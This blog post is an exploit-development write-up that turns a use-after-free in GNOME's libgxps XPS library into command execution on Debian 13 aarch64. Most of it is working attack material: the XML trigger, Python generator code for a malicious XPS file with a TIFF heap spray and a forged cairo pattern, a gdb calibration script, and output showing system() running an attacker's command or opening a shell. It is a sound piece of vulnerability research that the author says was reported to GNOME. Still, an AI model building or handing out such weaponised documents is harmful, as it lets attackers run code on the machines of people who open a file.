---
layout: blog
type: blog
title: "From Use-After-Free to Remote Code Execution: Exploiting GNOME's XPS Library on Debian 13"
description: "A parser error callback in libgxps frees an object it does not own. Six attributes later, that object is a function pointer the document author chose, and the hijack runs through cairo's own destructor graph, not the allocator."
keywords: "libgxps, GNOME, XPS, use-after-free, CWE-416, cairo, cairo_pattern_t, tcache, glibc, heap spray, TIFF, UTF-8, aarch64, Debian 13, exploit development, remote code execution, Evince"
author: "dwbruijn"
image: "/img/libgxps-uaf-rce/banner.png"
date: 2026-12-20
published: true
labels:
  - Vulnerability Research
  - Exploit Development
  - Linux
  - Reverse Engineering
---

![libgxps Use-After-Free to RCE Banner](../img/libgxps-uaf-rce/banner.png)

> **Scope**
>
> This blog covers **one stage** of a exploit chain that I developed recently by leveraging two 0-days in GNOME's ligxps, namely: turning a use-after-free in libgxps into control of the program counter with a controlled first argument, and from there into a `system()` call. The vulnerabilities exploited by the chain have been reported to GNOME's Security Team.
>
> The stage described below **assumes the heap and libc base addresses are already known**. In the full chain those come from a separate heap OOB read (that stage is not covered here).

| | |
|---|---|
| **Component** | libgxps 0.3.2 |
| **Class** | Use-after-free (CWE-416) |
| **Platform** | Debian 13, aarch64, glibc 2.44, cairo 1.18.4 |

libgxps is used to render XPS documents, the ZIP-of-XML page format that Evince, Atril and a handful of GNOME thumbnailers hand to cairo. It is a small library, about 15K lines, and it parses untrusted XML with GLib's SAX parser, GMarkup. That combination is where this bug lives: not in the drawing code, not in an image decoder, but in the ownership rules between a parser and the sub-parser it starts.

The interesting part of this bug is not the free. It is that the freed object is a struct of five pointers that the same function keeps filling in from document attributes, and that one of those pointers is handed to `cairo_pattern_destroy()` on the way out. cairo will happily walk a pattern's user-data array and call the destructor recorded in it. If we own the pattern's bytes, we own the call.

## The vuln: an error callback that frees a borrowed object

When `render_start_element()` in `gxps-page.c` comes across a `<Path>` element, it allocates a `GXPSPath` and then loops over the element's attributes. For every attribute value it first calls `expand_resource()`, because any value may be a `{StaticResource key}` reference that has to be looked up in the page's resource dictionary and it gets parsed in place.

*gxps-page.c: render_start_element()*

```c
path = gxps_path_new (ctx);                      /* g_new0, 120 bytes */

for (i = 0; names[i] != NULL; i++) {
        if (expand_resource (ctx->page, values[i], path)) {   /* may free(path) */
                GXPS_DEBUG (g_message ("expanded resource: %s", names[i]));
        } else if (strcmp (names[i], "Data") == 0) {
                path->data = g_strdup (values[i]);            /* write to dead object */
        } else if (strcmp (names[i], "Clip") == 0) {
                path->clip_data = g_strdup (values[i]);       /* write to dead object */
        } /* ... Fill, Stroke, Opacity, StrokeDashArray, ... */
}

gxps_path_parser_push (context, path);           /* dead pointer pushed */
```

`expand_resource()` opens a **second** `GMarkupParseContext` over the stored resource text and passes the caller's `GXPSPath` straight through as that context's `user_data`:

*gxps-page.c: expand_resource()*

```c
context = g_markup_parse_context_new (&resource_parser, 0, user_data, NULL);

ret = g_markup_parse_context_parse (context, resource, strlen (resource), NULL) &&
      g_markup_parse_context_end_parse (context, NULL);
g_markup_parse_context_free (context);
return ret;
```

When that nested parse fails, GMarkup does what it is supposed to do: it calls the parser's `error` callback with the `user_data` it was given. The path parser's callback is three lines long, and it is the whole bug:

*gxps-path.c: path_error()*

```c
static void
path_error (GMarkupParseContext *context, GError *error, gpointer user_data)
{
        GXPSPath *path = (GXPSPath *)user_data;
        gxps_path_free (path);     /* the caller still owns this */
}
```

The `error` callback frees an object that belongs to its caller's caller. `expand_resource()` returns `FALSE`, the `else if` ladder in `render_start_element()` resumes, and every remaining attribute is parsed into freed memory. The object is then pushed onto the parser stack and, when the element closes, freed a second time.

*The ownership break: the pointer travels down a frame as a borrow, but the error callback frees it as if it were an owner. Control returns to the top lane, which has no way to know its object is gone and keeps writing attributes into it.*

![The ownership break between render_start_element and expand_resource](../img/libgxps-uaf-rce/ownership-break.png)

## The target: picking the field that becomes a controlled call

`GXPSPath` is 120 bytes, which puts it in glibc's 0x80 size class. Five of its fields are pointers, and the function that tears it down dereferences three of them through cairo, we focus on the dereferenced ones:

*gxps-path.c:72-81*

```c
        g_free (path->data);                          /* 73 */
        g_free (path->clip_data);                     /* 74 */
        cairo_pattern_destroy (path->fill_pattern);   /* 75 */
        cairo_pattern_destroy (path->stroke_pattern); /* 76 */
        cairo_pattern_destroy (path->opacity_mask);   /* 77  <-- the one we want */
        g_free (path->dash);                          /* 78 */
        g_free (path);                                /* 80 */
```

*GXPSPath on LP64. Offsets verified against the compiled struct; the chunk is 120 bytes and lands in the 0x80 tcache bin.*

| Off | Field | Type | Role in the exploit |
|---:|---|---|---|
| 0 | ctx | pointer | clobbered by tcache metadata; unused after the free |
| 8 | data | `char *` | must be a valid heap pointer: `g_free` at line 73 |
| 16 | clip_data | `char *` | must be valid: `g_free` at line 74 |
| 24 | fill_pattern | `cairo_pattern_t *` | must be a real pattern or NULL |
| 32 | stroke_pattern | `cairo_pattern_t *` | must be a real pattern or NULL |
| 56 | dash | `double *` | `g_free` at line 78, after the hijack, so it does not matter |
| 96 | opacity | `double` | must be exactly `1.0` (see below) |
| **104** | **opacity_mask** | **`cairo_pattern_t *`** | **the target.** Last pointer reached; fully attacker-chosen |

`opacity_mask` is the right field for three reasons. It is the last pointer the teardown touches, so everything before it has to merely survive, not satisfy any constraints or cooperate in any way. It is passed to `cairo_pattern_destroy()`, which is a rich destructor rather than a plain `free()`. And in a document that declares no opacity mask, nothing else ever writes to offset 104, so whatever we leave there is what cairo gets. So now we have our delivery vehicle 🙂

## Stage 1: Triggering the free on demand

To make the nested parse fail we need a resource that is syntactically reachable but semantically broken. A `PathGeometry` with a `Transform` attribute that is not a matrix does it: the resource parses as XML, the path parser rejects the attribute value, GMarkup raises the error, and `path_error()` fires.

```xml
<FixedPage.Resources>
  <ResourceDictionary>
    <PathGeometry x:Key="k" Transform="bad"/>
  </ResourceDictionary>
</FixedPage.Resources>
```

Referencing it from the `Name` attribute of a `Path` frees the object before any other attribute has been parsed. `Name` is a convenient trigger because it is not meaningful to the renderer and can be placed first in document order:

```xml
<Path Name="{StaticResource k}" ... />
```

Attribute order in the source document is the same attribute order in GMarkup's `names[]` array, so the rest of the element is basically a small program that runs against a freed chunk.

The whole container is four small XML parts in a ZIP. Code blocks below captioned `gen_poc.py` come from the generator that writes the file, the others are libgxps or cairo source.

*gen_poc.py: the container, and the resource that fails to parse*

```python
RELS = ('<Relationships><Relationship Id="r1" Type="http://schemas.microsoft.com/xps/2005/06/'
        'fixedrepresentation" Target="/FixedDocSeq.fdseq"/></Relationships>')
SEQ  = '<FixedDocumentSequence><DocumentReference Source="/Documents/1/FixedDoc.fdoc"/></FixedDocumentSequence>'
DOC  = '<FixedDocument><PageContent Source="Pages/1.fpage"/></FixedDocument>'

# Stored as a resource, then re-parsed by expand_resource().
# Transform="bad" is what makes that nested parse fail.
RES  = ('<FixedPage.Resources><ResourceDictionary>'
        '<PathGeometry x:Key="k" Transform="bad"/>'
        '</ResourceDictionary></FixedPage.Resources>')

def write_xps(path, page, extra=None):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("_rels/.rels", RELS)
        z.writestr("FixedDocSeq.fdseq", SEQ)
        z.writestr("Documents/1/FixedDoc.fdoc", DOC)
        z.writestr("Documents/1/Pages/1.fpage", page)
        for n, b in (extra or {}).items():     # the sprayed TIFFs
            z.writestr(n, b)
```

A file containing nothing but this (no spray, no overlay) is enough to trigger a clean use-after-free under ASan, and here's the ASan report:
```
=================================================================
==321559==ERROR: AddressSanitizer: heap-use-after-free on address 0x50c000005688 at pc 0xffff96092f40 bp 0xfffffe3a3710 sp 0xfffffe3a3728
WRITE of size 8 at 0x50c000005688 thread T0
    #0 0xffff96092f3c in render_start_element ../../home/dwbruijn/Documents/libgxps/libgxps/gxps-page.c:591
    ...
0x50c000005688 is located 8 bytes inside of 120-byte region [0x50c000005680,0x50c0000056f8)
freed by thread T0 here:
    #0 0xffff967692b4 in free ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:52
    ...
previously allocated by thread T0 here:
    #0 0xffff96769e4c in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    ...
SUMMARY: AddressSanitizer: heap-use-after-free ../../home/dwbruijn/Documents/libgxps/libgxps/gxps-page.c:591 in render_start_element
Shadow bytes around the buggy address:
  0x50c000005400: fa fa fa fa fa fa fa fa 00 00 00 00 00 00 00 00
  0x50c000005480: 00 00 00 00 00 00 00 00 fa fa fa fa fa fa fa fa
  0x50c000005500: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x50c000005580: fa fa fa fa fa fa fa fa 00 00 00 00 00 00 00 00
  0x50c000005600: 00 00 00 00 00 00 00 00 fa fa fa fa fa fa fa fa
=>0x50c000005680: fd[fd]fd fd fd fd fd fd fd fd fd fd fd fd fd fa
  0x50c000005700: fa fa fa fa fa fa fa fa fd fd fd fd fd fd fd fd
  0x50c000005780: fd fd fd fd fd fd fd fd fa fa fa fa fa fa fa fa
  0x50c000005800: fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
  0x50c000005880: fa fa fa fa fa fa fa fa fd fd fd fd fd fd fd fd
  0x50c000005900: fd fd fd fd fd fd fd fd fa fa fa fa fa fa fa fa
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07 
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Stack use after scope:   f8
  Global redzone:          f9
  Global init order:       f6
  Poisoned by user:        f7
  Container overflow:      fc
  Array cookie:            ac
  Intra object redzone:    bb
  ASan internal:           fe
  Left alloca redzone:     ca
  Right alloca redzone:    cb
==321559==ABORTING
```

## Stage 2: Reclaiming the chunk with a string

The freed 120-byte chunk goes to the head of the 0x80 tcache bin. tcache is last-in-first-out and, for a single-threaded workload like this, completely deterministic: the next allocation that rounds into the same bin gets that exact chunk back. No grooming is required to win the race, because simply there is no race.

The `Clip` attribute is the vehicle. Its handler is a bare `g_strdup`, so the attribute's bytes become a heap allocation whose size we choose by choosing the string's length. A 110-byte value allocates 111 bytes, rounds into the 0x80 bin, and lands on the dead `GXPSPath`, overlaying the struct with text from the document.

*gxps-page.c:608*

```c
} else if (strcmp (names[i], "Clip") == 0) {
        path->clip_data = g_strdup (values[i]);   /* 111 bytes -> 0x80 bin -> the dead chunk */
}
```

Offset 104 (`opacity_mask`) is eight bytes, and the overlay supplies them from three different sources. Six come from the string itself. The seventh is the NUL terminator that `g_strdup` writes. The eighth is never written at all (it's a stale zero left over from the original `g_new0`), and it survives because nothing in between touches it.

*gen_poc.py: the overlay string*

```python
# 110 bytes -> g_strdup allocates 111 -> rounds into the same 0x80 bin as the
# 120-byte GXPSPath, so it lands on the freed chunk. Bytes 104..109 fall
# exactly on opacity_mask; g_strdup's NUL and one stale zero finish the field.
clip = b"A" * 104 + bytes([lo, hi]) + b"\xf0\xaa\xaa\xaa"
assert len(clip) == 110
```

*Overlaying the dead struct: the `Clip` string is allocated on top of the freed chunk and supplies six of the eight bytes of `opacity_mask`; `g_strdup`'s terminator and one untouched byte from the original zeroed allocation supply the rest. Attributes parsed after `Clip` then repair the fields the string trampled.*

![The Clip string overlaying the freed GXPSPath](../img/libgxps-uaf-rce/clip-overlay.png)

## Stage 3: Why the pointer has to be valid UTF-8

libgxps offers a more obvious write primitive than a string (SPOILER!!! we can't use it 🙂). `StrokeDashArray` parses into an array of `double`, and fourteen doubles overlay the struct exactly, index *n* landing on offset *8n*. It looks like the ideal way to place a pointer: a double is eight raw bytes.

It does not work, and the reason is simply incidental hardening. A userspace pointer such as `0x0000aaaaaaf04140` has all-zero exponent bits, which makes it a **subnormal** double. `gxps_value_get_double()` goes through `g_ascii_strtod()`, which sets `errno = ERANGE` on subnormal results, and the caller treats that as a parse failure:

```
$ python3 -c 'import struct; print(struct.unpack("<d", struct.pack("<Q", 0x0000aaaaaaf04140))[0])'
9.2711413024336e-310                         # subnormal -> ERANGE -> rejected
```

So the dash array can carry any *normal* 64-bit pattern but no pointer. It is still useful (the portable, address-independent proof of concept uses it to put `0x4142434445464748` into `opacity_mask` and show that value arrive in `cairo_pattern_destroy`'s first argument), but for a real pointer we are back to the `Clip` string.

*gen_poc.py: the address-independent variant, via StrokeDashArray*

```python
def dash_overlay(value, total=112):
    """14 doubles overlay the struct; index == byte_offset / 8.
         12 = opacity (must be 1.0 or the group stack asserts), 13 = opacity_mask."""
    f = struct.unpack("<d", struct.pack("<Q", value))[0]
    assert f >= 0, "gxps_value_get_double_non_negative() requires >= 0"
    s = repr(f)
    assert struct.unpack("<Q", struct.pack("<d", float(s)))[0] == value, "no exact round trip"

    vals = ["0"] * 14
    vals[12], vals[13] = "1", s
    i = 0
    while len(" ".join(vals)) < total:   # pad the *text* into [104,119] so the string
        j = i % 12                       # itself reclaims the chunk, is freed again,
        vals[j] += "0" if "." in vals[j] else ".0"   # and is handed to the array
        i += 1

    out = " ".join(vals)
    assert 104 <= len(out) <= 119 and len(out.split(" ")) == 14
    return out
```

Note the padding loop, the dash-array text is grown until its own `g_strdup` falls in the 0x80 class too, so the string reclaims the dead chunk, is freed when parsing finishes, and the array of doubles then reclaims it in turn. That is how a *double* ends up overlaying the struct rather than just being parsed from it.

A string in an XML attribute has to be well-formed UTF-8 with no interior NUL, and that constrains the pointer hard. On this platform heap addresses look like `0x0000aaaa_aaXXXXXX`: the two high bytes are zero (supplied, conveniently, by the terminator and the stale byte) and bytes 3–5 are `aa aa aa`. In UTF-8, `0xAA` is a *continuation* byte, which is illegal unless it follows a lead byte. Three continuation bytes demand a four-byte lead, so byte 2 must be `0xF0`, and `F0 AA AA AA` is a legal encoding of U+2AAAA.

That pins the shape of every address we can write:

```
  0x0000 aaaaaa F0 YY ZZ
         ^^^^^^ ^^ ^^^^^
         heap   |  two bytes we choose freely,
         prefix |  subject to being valid UTF-8 on their own
                |
                forced: the only lead byte that can carry aa aa aa

  chosen: ZZ = 0x40 '@',  YY = 0x41 'A'   ->  0x0000aaaaaaf04140
```

*gen_poc.py: deriving the one address we are allowed to use*

```python
lo, hi = 0x40, 0x41            # printable on their own, and 4-byte aligned
pattern = struct.unpack("<Q", bytes([lo, hi, 0xF0, 0xAA, 0xAA, 0xAA, 0, 0]))[0]  # 0x0000aaaaaaf04140
slot    = img29 + 0x8000
cmd_off = 0xC000               # command string, clear of pattern and slot

# The fake object has to live inside a sprayed buffer, so the spray must cover
# this address. img29 is the measured base of buffer #29 (discussed later)
p_off, s_off = pattern - img29, slot - img29
assert 0 <= p_off < W*H*4 and 0 <= s_off < W*H*4, \
    "0x%x not inside the IMG29 buffer at 0x%x; recalibrate" % (pattern, img29)
```

We get sixteen bits of freedom inside a window fixed by the encoding. The target address is therefore not negotiable, which turns the problem around: instead of pointing at our data, we have to *put* our data at `0x0000aaaaaaf04140`.

## Stage 4: Repairing the fields the overlay trampled

The `Clip` string writes 110 bytes of `'A'` across the whole struct, which leaves several fields holding `0x4141414141414141`. Teardown walks those fields before it reaches offset 104, so each one has to be made survivable first. The repair is simply more attributes, placed after `Clip` in document order:

*Each attribute is parsed in document order, so attributes after `Clip` write over the string's bytes.*

| Attribute | Writes | Why it is needed |
|---|---:|---|
| `Data="M 0,0 L 20,20"` | 8 | gives `g_free(path->data)` a real heap pointer |
| `Fill="#FF00FF00"` | 24 | a genuine solid `cairo_pattern_t` for line 75 |
| `Stroke="#FF0000FF"` | 32 | a genuine solid `cairo_pattern_t` for line 76 |
| `Opacity="1"` | 96 | restores exactly `1.0` (see below) |

`Opacity` is the subtle one. Several error paths in the element handler contain this:

```c
if (path->opacity != 1.0)
        cairo_pattern_destroy (gxps_render_context_pop_group (ctx));
```

and `gxps_render_context_pop_group()` begins with `g_assert()` that the top of libgxps' own cairo state stack is a `GROUP` entry. With `'A'`-filled bytes at offset 96 the opacity is a large garbage double, the branch is taken, the top of the stack is a `SAVE` entry, and the assertion aborts the process before anything interesting happens. Restoring the field to exactly `1.0` keeps that branch untaken.

Note what is *not* repaired: `dash` at offset 56 is left as `0x4141414141414141`, and `g_free` is called on it at line 78. That is one line *after* the hijack, so it never runs, and in a failed run, a segfault in `free()` with `0x4141...` in the argument register is the signature that the overlay worked but the forged object was wrong.

*gen_poc.py: assembling the page: trigger, overlay, repairs*

```python
page = (b'<FixedPage Width="100" Height="100" xml:lang="en">' + RES.encode()
        + "".join(draws).encode()                 # 40 ImageBrush sprays, Stage 5
        + b'<Path Name="{StaticResource k}"'       # 1. frees the object
          b' Clip="' + clip + b'"'                   # 2. overlays it, sets +104
          b' Data="M 0,0 L 20,20"'                # 3. repairs +8
          b' Fill="#FF00FF00"'                    #    repairs +24
          b' Stroke="#FF0000FF"'                  #    repairs +32
          b' Opacity="1"/>'                       #    repairs +96 to exactly 1.0
          b'</FixedPage>')
```

6 attributes, in that order, are the entire exploit on the document side. The first frees the object, the second rewrites it, and the last four make the teardown walk far enough to reach offset 104.

## Stage 5: Spraying the fake object into place

Stage 3 fixed the address. Now we need attacker bytes to exist there, which means growing the heap past `0xaaaaaaf04140` and filling it with content we control byte for byte. XPS gives us a good tool: images are decoded into heap buffers whose size we choose.

### Why TIFF and not PNG

libgxps reassembles every decoded pixel into cairo's ARGB32 layout by hand:

```c
*(guint32 *) p = (a << 24) | (r << 16) | (g << 8) | b;
```

Four source bytes become four destination bytes with no arithmetic, so a TIFF's pixel data passes into the heap unchanged: an arbitrary-bytes primitive with a four-byte granularity we can work around by laying structures out on four-byte boundaries. PNG goes through a decoder that forces the fourth byte of each group, and cannot express a pointer.

One libtiff detail matters. libgxps reads through the RGBA interface, which always returns *associated* (premultiplied) alpha. If the file declares `ExtraSamples = UNASSALPHA`, libtiff premultiplies on the way out and silently corrupts every byte. Declaring `ExtraSamples = ASSOCALPHA` makes it a straight copy:

*gen_poc.py: a TIFF whose decoded buffer is exactly the bytes we chose*

```python
def make_tiff(payload, width=W, height=H):
    npx = width * height
    assert len(payload) <= npx * 4, "payload too large"
    buf = bytearray(payload) + bytearray(npx * 4 - len(payload))

    px = bytearray(buf)
    px[0::4], px[2::4] = buf[2::4], buf[0::4]      # [b,g,r,a] -> [r,g,b,a]
    bio = io.BytesIO()
    Image.frombytes("RGBA", (width, height), bytes(px)).save(bio, format="TIFF",
                                                            compression=None)

    # PIL writes ExtraSamples = UNASSALPHA(2), which makes libtiff premultiply on
    # the way out and corrupt every byte. Patch the IFD entry to ASSOCALPHA(1).
    data = bytearray(bio.getvalue())
    ifd = struct.unpack_from("<I", data, 4)[0]
    for i in range(struct.unpack_from("<H", data, ifd)[0]):
        off = ifd + 2 + i * 12
        tag, typ, cnt = struct.unpack_from("<HHI", data, off)
        if tag == 338:
            struct.pack_into("<H", data, off + 8, 1)   # byte-exact passthrough
            return bytes(data)
    raise AssertionError("no ExtraSamples tag")
```

### Sizing the buffers

Each image is 128×240 pixels: 122,880 bytes, or `0x1e000`. The size is chosen to sit just under glibc's 128 KiB `mmap` threshold, so the buffers come from the `brk` heap and extend the same arena the `GXPSPath` lives in, instead of being handed out as independent mappings somewhere else entirely.

*gen_poc.py: forty buffers, one of them carrying the forged object*

```python
W, H, NIMG, MAGIC = 128, 240, 40, 0x0BADC0DE00000000   # 128*240*4 = 0x1e000

tiffs, draws = {}, []
for i in range(NIMG):
    # filler doubles as a search needle for locating the buffer in gdb
    buf = bytearray(struct.pack("<Q", MAGIC + i) * (W * H // 2))

    if i == 29:
        for off, raw in fake:                  # the pattern + slot, Stage 6
            buf[off:off+len(raw)] = raw
        if cmd is not None:
            cb = cmd.encode() + b"\x00"
            buf[cmd_off:cmd_off+len(cb)] = cb   # the command string

    tiffs["s%02d.tif" % i] = make_tiff(bytes(buf))
    draws.append('<Path Data="M 0,0 L 10,10 L 0,10 Z"><Path.Fill>'
                 '<ImageBrush ImageSource="/s%02d.tif" Viewbox="0,0,4,4" '
                 'Viewport="0,0,4,4"/></Path.Fill></Path>' % i)
```

Forty of them, drawn by forty `ImageBrush` elements placed before the malicious `Path`, add about 4.7 MiB. Measured at the moment the bug triggers:

```
(gdb) info proc mappings
      0x0000aaaaaaac1000 0x0000aaaaab088000 0x5c7000  rw-p  [heap]
                             ^ 5.8 MiB -- the pinned target sits inside

(gdb) find /g1 0xaaaaaaac1000, 0xaaaaab088000, 0x0badc0de0000001d
0xaaaaaaef31d0      <-- buffer #29, located by its magic filler
1 pattern found.
```

That address is the one input the generator cannot derive by itself, so calibration is a single scripted run: break at the resource lookup (by which point all forty images are decoded) and search the heap for the filler of buffer #29.

*Calibration: one run, then feed the address back to the generator*

```bash
$ gdb -q -batch \
    -ex start -ex 'break gxps_resources_get_resource' -ex continue \
    -ex 'find /g1 0xaaaaaaac1000, 0xaaaaab088000, 0x0badc0de0000001d' \
    -ex 'print (void*)&system' \
    --args ./xpstopng poc.xps out

# the chosen address must land inside that buffer:
#   img29 <= 0xaaaaaaf04140 < img29 + 0x1e000
# if it does not, pick the neighbouring image index.
```

*Heap after the spray: forty sub-threshold image buffers extend the `brk` heap past the address the UTF-8 encoding forced on us. The fake pattern, its user-data slot and the command string all live inside a single decoded image, so one buffer's contents supply the entire forged object graph.*

![The brk heap after the TIFF spray](../img/libgxps-uaf-rce/heap-spray.png)

## Stage 6: The forged pattern, and the call cairo makes for us

Now the payoff 🙂. `cairo_pattern_destroy()` is not a `free()` wrapper; it is a destructor that drops a reference and, on the last one, finalises the object, including the generic user-data array that cairo attaches to every object so that callers can hang their own data off it with a destroy notifier. Finalising that array means calling those notifiers:

```
cairo_pattern_destroy (pattern)
  -> if (! _cairo_reference_count_dec_and_test (&pattern->ref_count)) return;
  -> _cairo_pattern_fini (pattern)
      -> _cairo_user_data_array_fini (&pattern->user_data)
          -> while (num_slots--)
                 if (slots[num_slots].user_data && slots[num_slots].destroy)
                     slots[num_slots].destroy (slots[num_slots].user_data);
```

That last line is an indirect call through a function pointer read out of a heap structure, with its argument read from the adjacent field. If we own the pattern, we own both. There is no vtable to forge, no fake surface, no backend to emulate: thirteen fields of a `cairo_pattern_t` and a 24-byte slot are the whole payload:

*gen_poc.py: the entire payload: a pattern and a 24-byte slot*

```python
# offsets are into the decoded pixels of image #29
fake = [(p_off +  0, struct.pack("<I", 1)),    # ref_count = 1 -> dec_and_test() fires
        (p_off +  4, struct.pack("<I", 0)),    # status = CAIRO_STATUS_SUCCESS
        (p_off +  8, struct.pack("<I", 1)),    # user_data.size
        (p_off + 12, struct.pack("<I", 1)),    # user_data.num_elements -> one slot
        (p_off + 16, struct.pack("<I", 24)),   # user_data.element_size
        (p_off + 24, struct.pack("<Q", slot)), # user_data.elements -> our slot
        (p_off + 48, struct.pack("<I", 0)),    # type = CAIRO_PATTERN_TYPE_SOLID

        (s_off +  0, struct.pack("<Q", 0x1111111111111111)),  # key, never checked
        (s_off +  8, struct.pack("<Q", arg)),                 # user_data -> x0
        (s_off + 16, struct.pack("<Q", pc))]                  # destroy   -> pc
```

### Surviving cairo_mask on the way

One last thing that we have to do whcih is easy to miss. Before the teardown runs, the element handler does this:

```c
if (path->opacity_mask) {
        gxps_render_context_pop_group_to_source (ctx);
        cairo_mask (ctx->cr, path->opacity_mask);   /* our forged pointer, early */
}
```

The forged pattern is handed to `cairo_mask()` before it is handed to `cairo_pattern_destroy()`. If that call were to take a reference, the reference count would reach 2 and the destructor would merely decrement it: no finalisation, no indirect call. Declaring the pattern `SOLID` with `CAIRO_STATUS_SUCCESS` gets it accepted and passed through without a lasting reference. Verified at both entry points:

```
cairo_mask ENTRY:            x1(pattern)=0xaaaaaaf04140  ref_count=1  status=0
cairo_pattern_destroy ENTRY: pattern=0xaaaaaaf04140      ref_count=1
```

The count is still 1, so `dec_and_test()` drops it to zero and finalisation proceeds.

*The forged object graph: three hops from a freed struct field to an indirect call, every one of them a structure cairo expects to find. The hijack never touches allocator metadata.*

![The forged cairo_pattern_t object graph](../img/libgxps-uaf-rce/object-graph.png)

## Stage 7: From PC control to a command

With `pc` and `x0` both controlled by us, we can demonstrate RCE simply. Pointing `destroy` at `_exit` and `user_data` at a small integer makes the hijack observable as an exit status, which is the cleanest possible evidence that the call happened and that the argument arrived intact:

```
$ gen_poc.py pc poc.xps 0xfffff779fc80 0x63 0xaaaaaaef31d0
    fake pattern 0xaaaaaaf04140 (IMG29+0x10f70)
    fake slot    0xaaaaaaefb1d0 (IMG29+0x8000)
    pc=0x0000fffff779fc80  x0=0x0000000000000063

$ xpstopng poc.xps out ; echo "EXIT: $?"
EXIT: 99                                   # 0x63 so _exit() ran with our argument
```

For a command, the string goes into the spray alongside the fake object (the same decoded image, at a fixed offset) and `user_data` points at it. One branch in the generator does exactly that: when a command is given, `pc` is `system` and `x0` is redirected from a caller-supplied value to the address of the embedded string.

*gen_poc.py: pointing x0 at the embedded command so the call is system(cmd)*

```python
if cmd is not None:
    arg = img29 + cmd_off        # x0 -> the command string baked into image #29
    assert 0 <= cmd_off < W*H*4

# ... later, inside the i == 29 buffer (Stage 5):
if cmd is not None:
    cb = cmd.encode() + b"\x00"                 # NUL-terminated for system()
    buf[cmd_off:cmd_off+len(cb)] = cb

# invoked as:  gen_poc.py shell poc.xps <&system> <img29> '/bin/sh'
#   -> destroy = &system,  user_data = &"/bin/sh"  ->  system("/bin/sh")
```

```
$ gen_poc.py shell poc.xps 0xfffff77292c0 0xaaaaaaef31d0 'id > /tmp/poc/out'
    fake pattern 0xaaaaaaf04140 (IMG29+0x10f70)
    fake slot    0xaaaaaaefb1d0 (IMG29+0x8000)
    cmd string   0xaaaaaaeff1d0 (IMG29+0xc000): 'id > /tmp/poc/out'
    pc=0x0000fffff77292c0  x0=0x0000aaaaaaeff1d0

$ xpstopng poc.xps out
Segmentation fault                          # after the command, see below

$ cat /tmp/poc/out
uid=1000(user) gid=1000(user) groups=1000(user),24(cdrom),...
```

The command runs as the user that opened the document. The trailing `SIGSEGV` is the process falling off the end of `system()`'s return into a teardown that was never going to survive: `g_free(path->dash)` with `0x4141414141414141` in it, from Stage 4. It happens strictly after the command has executed. A real chain would set up a clean return or simply not care; a proof of concept does not need to.

Using `/bin/sh` as the command instead gives an interactive shell on the tool's standard input and output.

## What about all the glibc mitigations?

It is worth looking at what the platform's defences contributed here, because the answer is mostly "nothing".

### Allocator hardening was never engaged

glibc 2.44 carries safe-linking, tcache entry keys, and no `__free_hook` or `__malloc_hook` at all; they survive only as dead version symbols. None of it applies. We never forge a chunk header, never corrupt a free-list pointer, never aim an allocation anywhere. The one allocator behaviour we rely on is that a freed chunk is handed back to the next same-size request, which is the allocator working correctly. The hijack travels entirely through cairo's own object graph.

There is even a second use-after-free inside the teardown that passes unnoticed for the same reason. Because `clip_data` points at the chunk that *is* the dead struct, line 74's `g_free(path->clip_data)` frees it, and lines 75–77 then read `fill_pattern`, `stroke_pattern` and `opacity_mask` out of freed memory. tcache writes its next pointer and key into the first sixteen bytes only, so offsets 24, 32 and 104 come back intact.

### PAC and BTI do not cover our call

On aarch64, pointer authentication signs return addresses, but we never actually return. Branch target identification constrains where an indirect branch may land, and this one lands on a function's entry point, which is exactly where a `BTI` landing pad sits. The hijacked call is an ordinary indirect call through a function-pointer field, which is what `_cairo_user_data_array_fini` is written to do. Forward-edge CFI would address it, but neither PAC nor BTI is forward-edge CFI.

### What actually stands in the way

ASLR was the only obstacle. Everything above needs two bases: the `brk` heap, to know where the spray lands, and libc, to know where `system` is. The UTF-8 constraint makes the heap requirement very sharp: the fake object must appear at one specific address, not just somewhere in a sprayed region.

Those addresses are inputs to this stage, supplied by the separate heap OOB read vulnerability mentioned in the scope section.

## Conclusion

No Heap Feng Shui, no House of XXX techniques... Just the program's own components turned against itself and heap spraying.
